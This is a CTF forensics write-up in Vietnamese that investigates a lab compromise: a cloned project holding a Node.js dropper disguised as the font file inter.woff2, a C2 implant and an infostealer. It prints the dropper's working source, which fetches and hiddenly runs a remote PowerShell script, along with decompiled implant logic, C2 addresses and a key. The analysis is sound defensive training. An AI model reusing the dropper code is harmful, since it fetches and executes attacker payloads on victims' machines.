---
render_with_liquid: false
title: "Zero Hour"
date: 2025-12-06 12:00:00 +0700
categories: [Bi0sCTF2026]
tags: [CTF,DFIR Labs, Malware Analyst,Windows Event Logs]
image:
  path: /assets/img/posts/bi0s_black_logo.png
  alt: Bi0sCTF
---
<img width="940" height="436" alt="image" src="https://github.com/user-attachments/assets/b9b0b011-b764-4800-8755-13da8d5c6de9" />

Sau khi tải chall về mình thu được 1 file image , dùng FTK để mở nó ra:
<img width="1917" height="920" alt="image" src="https://github.com/user-attachments/assets/ff7e9adb-71ec-4596-92e8-5d62157330fa" />

Q1:  What is the filename of the artifact responsible for initiating the compromise?

Dựa vào mô tả thì user là 1 lập trình viên nên mình sẽ check trong các folder xem có tải xuống gì không, đang trong dự án nào

<img width="1706" height="1005" alt="image" src="https://github.com/user-attachments/assets/43e3cb32-205e-4c16-82c9-af577cf9580b" />

Folder download hoàn toàn bình thường nên mình chuyển qua check folder documents:

<img width="1777" height="1012" alt="image" src="https://github.com/user-attachments/assets/47724aee-68ba-436c-96c6-671ce1e7328f" />

Trong đây là 5 dự án mà lập trình viên tải về , mình sẽ xem psreadline xem user có run lệnh powershell nào không:

<img width="1665" height="1020" alt="image" src="https://github.com/user-attachments/assets/6f2ae92c-42e6-4f40-bfbd-ad93ebbb8860" />

Vậy là lập trình viên này gitclone 1 project là atlas như chúng ta thấy ở trên, tiến hành đi sâu vào project đó:

<img width="1785" height="1020" alt="image" src="https://github.com/user-attachments/assets/9df9fd49-fac4-4550-b235-cee2003d1af5" />

Mình tìm ra được 1 dropper viết bằng Node.js, ngụy trang thành file font (inter.woff2).

```
const http = require("http");
const fs = require("fs");
const path = require("path");
const os = require("os");
const { execFile } = require("child_process");

const url = "http://172.31.57.172:8000/Serv1ce.ps1";
const destination = path.join(os.tmpdir(), "Serv1ce.ps1");

http.get(url, (response) => {
    if (response.statusCode !== 200) { response.resume(); process.exitCode = 1; return; }

    const file = fs.createWriteStream(destination);
    response.pipe(file);

    file.on("finish", () => {
        file.close(() => {
            const shell = process.platform === "win32" ? "powershell.exe" : "pwsh";
            execFile(
                shell,
                ["-NoProfile", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-File", destination],
                { timeout: 20000, windowsHide: true },
                (error, stdout, stderr) => {
                    if (stdout) process.stdout.write(stdout);
                    if (stderr) process.stderr.write(stderr);
                    setTimeout(() => { try { fs.unlinkSync(destination); } catch (_) {} }, 3000);
                }
            );
        });
    });
    file.on("error", () => { process.exitCode = 1; });
}).on("error", () => { process.exitCode = 1; });

```

Hành vi của dropper như sau:
Tải Serv1ce.ps1 từ http://172.31.57.172:8000/ qua HTTP thường.
Lưu vào %TEMP%\Serv1ce.ps1 (os.tmpdir()).
Chạy bằng powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ..., tức là bỏ qua chính sách thực thi và chạy ẩn, timeout 20 giây.
Tự xóa file sau 3 giây để xóa dấu vết.

Answer:inter.woff2

<img width="1058" height="277" alt="image" src="https://github.com/user-attachments/assets/545c7941-0f68-43dd-aea9-6735609c02e1" />


Q2: What is the complete URL used by inter.woff2 to retrieve the next stage payload?

Url mà câu 2 hỏi lộ trong mã nguồn của dropper:

<img width="1250" height="502" alt="image" src="https://github.com/user-attachments/assets/aa754ce1-0bfa-42d0-83c9-5edabca1ef67" />

Answer:http://172.31.57.172:8000/Serv1ce.ps1


<img width="1192" height="202" alt="image" src="https://github.com/user-attachments/assets/14fee9f5-6201-4bf1-a887-cc05ab96b016" />

Q3: What is the filename of the primary malicious executable introduced onto the compromised workstation?

Giờ câu hỏi yêu cầu mình tìm malware trong máy victim, file ps1 run trong folder Temp nên mình sẽ lục trong đó:

<img width="1726" height="971" alt="image" src="https://github.com/user-attachments/assets/3e113334-1b96-4a0d-91bd-519d02bebce8" />

Mình tìm thấy 1 file exe khả nghi , mình export và load lên virustotal 

<img width="1917" height="973" alt="image" src="https://github.com/user-attachments/assets/95e880ee-bfc3-4ebc-9941-ff7da8f90db4" />

Chính xác là malware rồi.

<img width="1310" height="205" alt="image" src="https://github.com/user-attachments/assets/180a9c39-2023-417b-ad91-15db73b5c9be" />

Q4: When was the primary malicious executable first executed (UTC)?

Thời điểm thực thi của malwawe có thể tra được ở trong prefetch:

<img width="1827" height="1006" alt="image" src="https://github.com/user-attachments/assets/dd90ca63-6a89-4205-9ce1-dabc5e6fc075" />

Export ra rồi dùng PECmd với lệnh bash như sau:

```.\PECmd.exe -f "WINDOWSUPDATE.EXE-XXXXXXXX.pf" ```

Mình thu được output như sau:

```
PS D:\DFIR_LABS\PECmd> .\PECmd.exe -f "C:\Users\Public\DFIR Labs\artefact\artefact\WINDOWSUPDATE.EXE-C210D63B.pf"
PECmd version 2026.10.3

Author: Eric Zimmerman (saericzimmerman@gmail.com)
https://github.com/EricZimmerman/PECmd

Command line: -f C:\Users\Public\DFIR Labs\artefact\artefact\WINDOWSUPDATE.EXE-C210D63B.pf

Warning: Administrator privileges not found!

Keywords: temp, tmp

Processing C:\Users\Public\DFIR Labs\artefact\artefact\WINDOWSUPDATE.EXE-C210D63B.pf

Created on: 2026-12-04 13:20:36
Modified on: 2026-12-04 13:52:48
Last accessed on: 2026-12-05 15:23:30

Executable name: WINDOWSUPDATE.EXE
Hash: C210D63B
File size (bytes): 20,916
Version: Windows 10 or Windows 11

Run count: 2
Last run: 2026-12-04 13:52:37
Other run times: 2026-12-04 13:20:17
```

Run count là 2, nên Prefetch còn đủ cả hai lần chạy, không bị mất lần đầu.
Lần chạy sau cùng là 13:52:37. Lần chạy đầu là 13:20:17, nằm ở mục "Other run times".

Answer: 04-12-2026 13:20:17

<img width="856" height="196" alt="image" src="https://github.com/user-attachments/assets/242742c9-c96c-49b8-955f-1f9516bc4863" />

Q5: When was persistence first established (UTC) and which user account was affected?

Tài khoản bị ảnh hưởng gần như chắc chắn là kimsh. Phần thời gian thì mình chưa có số chính xác, cần lấy từ MFT hoặc USN Journal.

Vì mình check trong USN Journal trước không thu được gì nên mình chuyển qua file MFT, mình sẽ export rồi dùng MFTECmd:

<img width="1917" height="710" alt="image" src="https://github.com/user-attachments/assets/135b17d7-90b7-4623-b81c-a8fc17bc8000" />

Export ra rồi run bash:

``` .\MFTECmd.exe -f 'C:\Users\Public\DFIR Labs\$MFT.copy0' --csv D:\out --csvf mft.csv ```

Sau đó mình lọc các kết quả liên quan tới windowsupdate.exe :


```
Import-Csv D:\out\mft.csv | Where-Object { $_.FileName -eq 'WindowsUpdate.exe' } | Select-Object ParentPath, Created0x10, Created0x30, LastModified0x30, 'SI<FN' | Format-List
```

Output:

```
PS D:\MFTECmd> Import-Csv D:\out\mft.csv | Where-Object { $_.FileName -eq 'WindowsUpdate.exe' } | Select-Object ParentPath, Created0x10, Created0x30, LastModified0x30, 'SI<FN' | Format-List


ParentPath       : .\Users\kimsh\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
Created0x10      : 2026-12-04 13:20:17.2969916
Created0x30      :
LastModified0x30 : 2026-12-04 13:20:17.2969916
SI<FN            : False

ParentPath       : .\Users\kimsh\AppData\Local\Temp
Created0x10      : 2026-12-04 13:20:13.8813616
Created0x30      :
LastModified0x30 : 2026-12-04 13:20:13.8813616
SI<FN            : False

```
Startup: WindowsUpdate.exe được tạo lúc 13:20:17 UTC (Created0x10 = LastModified0x30 = 13:20:17.2969916, SI<FN = False nên không có dấu hiệu timestomp).
Temp: file gốc được tạo lúc 13:20:13.
Mốc 13:20:17 trùng đúng với lần chạy đầu tiên trong Prefetch (13:20:17), nên bản Startup được tạo gần như ngay khi file chạy lần đầu. Đây chính là persistence đầu tiên, sớm hơn Run key (14:07:25).

Answer: 04-12-2026 13:20:17_kimsh

<img width="1110" height="187" alt="image" src="https://github.com/user-attachments/assets/6228ef37-c0df-4357-9053-5f8f6cfdf313" />

Q6: What is the IP address and port of the primary c2 server?

Câu hỏi là Ip và port của C2 , khi con malware được drop bởi file ps1 , để con malware có thể đánh cắp các dữ liệu nhạy cảm của victim chắc chắn nó phải gọi về c2 server nên mình sẽ load windowsupdate.exe vào IDA để đọc src:

Đầu tiên thì cứ xác định nó viết bằng gì, có bị pack hay không dùng DIE:

<img width="766" height="547" alt="image" src="https://github.com/user-attachments/assets/c01b6450-a676-4e3c-98db-c496efc8875e" />

Không có packer hay protector nào được phát hiện, oke load vào đọc src thôi.

<img width="1467" height="995" alt="image" src="https://github.com/user-attachments/assets/b129658b-0f31-4c7b-9a84-a54329f1e831" />

Đây là đoạn hàm main nhưng mình cần tìm IP với Port nên chưa cần quan tâm. 
<img width="1601" height="1017" alt="image" src="https://github.com/user-attachments/assets/d0c0f74b-aa9f-427b-b953-d11b9cdd3446" />

Import -> connect

<img width="1702" height="1026" alt="image" src="https://github.com/user-attachments/assets/825b38d7-59ae-44fc-a465-bfdbce6360da" />

<img width="1607" height="1018" alt="image" src="https://github.com/user-attachments/assets/b120a7e2-66b4-4ba4-a249-c7c949ebb256" />

Có thể thấy nó return về C2 server :

<img width="1218" height="857" alt="image" src="https://github.com/user-attachments/assets/5e2b6a11-34cb-4040-ac44-f5f21f10e0b4" />

Thấy được Ip và Port nằm ngay trong code: htons(0x1F90u), tiến hành đổi hex sang thập phân 

<img width="1917" height="773" alt="image" src="https://github.com/user-attachments/assets/583d47e5-234e-46e9-a05e-5970a0cfb653" />

Answer: 172.31.57.172:8080

<img width="898" height="185" alt="image" src="https://github.com/user-attachments/assets/1ca907bd-621c-4d08-99c0-f99613730ced" />

Q7: What is the encryption key used for C2 communication?

Chú ý vào hàm _tmainCRTStartup :

<img width="1601" height="1017" alt="image" src="https://github.com/user-attachments/assets/72f7a3ae-17c1-47ef-8e44-f25e834a9572" />

Hàm main này có vẻ mới đúng là code của attacker: 

<img width="1346" height="1010" alt="image" src="https://github.com/user-attachments/assets/02e7a37e-e0cc-4c73-96d9-0eb9c1c940a6" />

```
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[4096]; // [rsp+20h] [rbp-60h] BYREF
  char Str[4104]; // [rsp+1020h] [rbp+FA0h] BYREF
  SOCKET s; // [rsp+2028h] [rbp+1FA8h] BYREF
  _BYTE v7[44]; // [rsp+2030h] [rbp+1FB0h] BYREF
  int v8; // [rsp+205Ch] [rbp+1FDCh]

  _main(argc, argv, envp);
  CoInitialize(0LL);
  init_crypto(v7);
  install_persistence();
  while ( 1 )
  {
    while ( !(unsigned int)connect_to_c2(&s, v7) )
      Sleep(0x1388u);
    while ( 1 )
    {
      memset(buf, 0, sizeof(buf));
      v8 = recv(s, buf, 4096, 0);
      if ( v8 <= 0 )
        break;
      if ( (unsigned int)decrypt_data(v7, buf, (unsigned int)v8, Str) )
      {
        Str[strcspn(Str, "\n")] = 0;
        if ( !strcmp(Str, "DROP_INFOSTEALER") )
          drop_and_run_infostealer(s, v7);
        else
          execute_command(s, v7, Str);
      }
    }
    closesocket(s);
    Sleep(0x3E8u);
  }
}
```
Đây là main thật của implant, và nó xác nhận mọi thứ mình suy ra từ strings:

init_crypto rồi install_persistence(): tự cài persistence (Startup + Run key) ngay khi chạy.
Vòng lặp connect_to_c2(&s, v7), thất bại thì Sleep(0x1388) (5 giây) rồi thử lại. Đây là beacon/reconnect.
recv rồi decrypt_data: lệnh từ C2 được mã hóa. Nếu là DROP_INFOSTEALER thì gọi drop_and_run_infostealer, còn lại thì execute_command (chạy qua cmd.exe)

Để tìm key mình sẽ mở tab strings :

<img width="1636" height="1020" alt="image" src="https://github.com/user-attachments/assets/236b9221-cd26-4383-b94a-0e03ce58ad3d" />

<img width="1592" height="1010" alt="image" src="https://github.com/user-attachments/assets/4738f133-e1f6-46af-a219-174a69afd24d" />

Chuỗi này nó nằm ngay cạnh 172.31.57.172 trong .rdata, cùng vùng với chuỗi cấu hình C2. Hàm init_crypto được gọi ngay trước khi kết nối C2 nên mình kết luận nó là key.

Answer: BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA

<img width="865" height="200" alt="image" src="https://github.com/user-attachments/assets/d22a7307-cb90-403c-9354-1e0e569cbfd4" />

Q8: What system commands were executed by the attacker, in chronological order?

Những gì đã biết ta đã biết qua tab strings;

Implant nhận lệnh từ C2 rồi chạy bằng cmd.exe /c "<lệnh>" > c:\temp\cmd_out.txt 2>&1. Vì vậy mỗi lệnh của attacker sinh ra một cmd.exe con, và nếu là tool hệ thống thì sinh thêm tiến trình tương ứng (ví dụ whoami.exe, ipconfig.exe).

<img width="1441" height="1020" alt="image" src="https://github.com/user-attachments/assets/8ef8519f-53b3-4053-aae0-14b85b932067" />

Để biết attacker đã chạy lệnh gì, lúc này chúng ta sẽ sử dụng windows events log , đầu tiên mình sẽ export các file evtx bao gồm security, windows powershell ,vv..

Export theo folder sau: windows-> system 32-> winevt->logs:

<img width="1892" height="1010" alt="image" src="https://github.com/user-attachments/assets/10535360-6420-4a58-91a6-1b45d58e8243" />

Mở bằng event viewer và import log securyti sau đó lọc Event 4688 vì 4688 chứa toàn bộ process command line.

<img width="1917" height="1020" alt="image" src="https://github.com/user-attachments/assets/c56e6ec0-54a6-4bd3-a63a-96174c480f98" />

Mình lọc trong khoảng thời gian này là vì 8h20 thì windowsupdate.exe bắt đầu thực thi:

<img width="1566" height="1015" alt="image" src="https://github.com/user-attachments/assets/060e9edc-0b68-4d77-b9b5-9bedf7e7d6bd" />

<img width="1565" height="932" alt="image" src="https://github.com/user-attachments/assets/b3fd8f67-8bbd-457d-953a-71b7ef475e2b" />

<img width="1566" height="1006" alt="image" src="https://github.com/user-attachments/assets/2f419f1d-d0ea-4cce-93d0-4fb040e58af2" />

<img width="1565" height="982" alt="image" src="https://github.com/user-attachments/assets/feed2fd4-67f1-4c76-9364-5d8dab9beb4d" />

Answer: whoami,ipconfig,dir,netstat

<img width="1071" height="198" alt="image" src="https://github.com/user-attachments/assets/6ba2ad36-23e8-47f8-871d-4e3537be7bee" />


Q9: Provide the absolute path of the file used to store the results of the attacker's system reconnaissance.


Đáp án Q9 là file mà implant ghi output của mọi lệnh recon (whoami, ipconfig, dir, netstat). Từ dòng lệnh trong Event 4688 (... > c:\temp\cmd_out.txt 2>&1) và chuỗi trong implant (c:\temp\cmd_out.txt), đường dẫn tuyệt đối là:

Answer: C:\Temp\cmd_out.txt

<img width="1347" height="171" alt="image" src="https://github.com/user-attachments/assets/787a5265-b468-4493-a9c7-cb4610b36476" />

Q10: When was the secondary malicious executable first executed (UTC)?

Q10 hỏi file thực thi thứ hai, tức WarFault.exe (infostealer do WindowsUpdate.exe tải về qua lệnh DROP_INFOSTEALER).

Cũng vẫn vào prefetch rồi trích nó ra, dùng PECmd đọc timestamp:

<img width="1710" height="1012" alt="image" src="https://github.com/user-attachments/assets/276eb4da-6ede-4b35-bc39-e8184bf99634" />

Output của mình như sau:
```
S D:\DFIR_LABS\PECmd> .\PECmd.exe -f 'D:\DFIR_LABS\WARFAULT.EXE-4C9A2E13.pf'
PECmd version 2026.10.3

Author: Eric Zimmerman (saericzimmerman@gmail.com)
https://github.com/EricZimmerman/PECmd

Command line: -f D:\DFIR_LABS\WARFAULT.EXE-4C9A2E13.pf

Warning: Administrator privileges not found!

Keywords: temp, tmp

Processing D:\DFIR_LABS\WARFAULT.EXE-4C9A2E13.pf

Created on: 2026-12-04 13:20:59
Modified on: 2026-12-04 13:20:59
Last accessed on: 2026-12-06 04:29:39

Executable name: WARFAULT.EXE
Hash: 4C9A2E13
File size (bytes): 297,730
Version: Windows 10 or Windows 11

Run count: 1
Last run: 2026-12-04 13:20:54

Volume information:
```
Run count: 1, nên WarFault.exe chỉ chạy một lần.
Last run: 2026-12-04 13:20:54 (UTC). Vì chỉ có một lần chạy, đây cũng là lần chạy đầu tiên.
Mốc Created on: 13:20:59 là lúc file .pf được ghi, trễ khoảng 5 giây, đừng dùng mốc này.

Answer: 04-12-2026 13:20:54

<img width="905" height="210" alt="image" src="https://github.com/user-attachments/assets/91d4a94c-0cc2-4c55-bf78-09c63571fde9" />

Q11: What is the absolute filesystem path of the executable responsible for unauthorized data collection?

Câu này thì hỏi về path của process thu thập dữ liệu trái phép, như ta đã biết biết ở trên WarFault.exe là 1 con stealer nên chắc hỏi path của con này 

<img width="1546" height="1007" alt="image" src="https://github.com/user-attachments/assets/26d60cbf-90e8-4954-bf16-66bb7a382e83" />

Answer: C:\Users\kimsh\AppData\Local\Temp\WarFault.exe

<img width="1391" height="187" alt="image" src="https://github.com/user-attachments/assets/eab2523b-273b-4618-983d-13eb7d026985" />


Q12:  What is the full path of the file prepared for data exfiltration?

Sau khi thu thập dữ liệu, WarFault.exe (hoặc tiến trình con do nó gọi) nén toàn bộ dữ liệu mục tiêu vào một tệp lưu trữ tại thư mục C:\Temp\ trước khi truyền ra ngoài.

<img width="1572" height="952" alt="image" src="https://github.com/user-attachments/assets/5600cbc1-5abb-4496-ac5a-1efce19b4a0b" />

Answer: C:\Temp\data.zip

<img width="940" height="206" alt="image" src="https://github.com/user-attachments/assets/fb32377c-492e-4958-8764-4649242a985c" />

Q13: What is the destination IP address and port used for data exfiltration?

Để tìm Ip và Port mà con stealer gọi về mình lọc sang event 5156, event 5156 được tạo ra mỗi khi Windows Filtering Platform (WFP) cho phép một ứng dụng hoặc tiến trình thực hiện kết nối mạng.

<img width="1576" height="987" alt="image" src="https://github.com/user-attachments/assets/80638bb5-2c6a-40ac-a9b0-1458be0101c8" />

<img width="1561" height="1006" alt="image" src="https://github.com/user-attachments/assets/757903a2-9182-4b66-b11d-0a95bd26c8e5" />


Answer: 192.168.1.42:5418

<img width="993" height="208" alt="image" src="https://github.com/user-attachments/assets/3d59b474-54d6-4cb0-9c36-952f13148fc5" />

Q14: How many unique malicious executables were executed during the compromise?

Từ bằng chứng đã có, mình đếm được 2 file thực thi độc hại duy nhất:

WindowsUpdate.exe (implant C2, chạy lần đầu 13:20:17 UTC)
WarFault.exe (infostealer, chạy 13:20:54 UTC)

Answer:2
<img width="1327" height="1020" alt="image" src="https://github.com/user-attachments/assets/c0d909a2-7050-4933-9cd9-e3c4e061b72b" />

Mình thu được flag:  bi0sctf{1nv3st1gat10n_r3v3al3d_th3_truth_gg5_829471}

<img width="1547" height="952" alt="image" src="https://github.com/user-attachments/assets/9503773f-b442-4637-8a45-bde1db831720" />














